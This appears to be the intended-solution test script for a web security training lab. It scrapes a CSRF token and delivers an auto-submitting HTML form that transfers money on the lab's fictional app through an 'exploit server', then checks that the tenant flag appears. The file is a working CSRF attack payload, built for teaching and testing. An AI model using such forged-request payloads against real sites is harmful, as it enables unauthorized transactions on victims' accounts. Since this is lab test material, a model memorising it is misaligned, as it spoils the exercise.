import { assert, type Ctx } from '../../cli/harness.ts';
const deliver = async (c: Awaited<ReturnType<Ctx['enter']>>, page: string, url?: string) => {
  await c.post('/exploit-server', { html: page });
  return c.post('/exploit-server/deliver', url ? { url } : {});
};
const form = (token: string) =>
  '<form method="post" action="https://app.northwind.example/transfer"><input name="csrf" value="' +
  token +
  '"><input name="to" value="you"><input name="amount" value="50"></form><script>document.forms[0].submit()</script>';

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  const token = /name="csrf" value="([0-9a-f]+)"/.exec((await c.get('/site/wallet')).text)![1]!;
  await deliver(c, form(token));
  const r = await c.get('/objective');
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
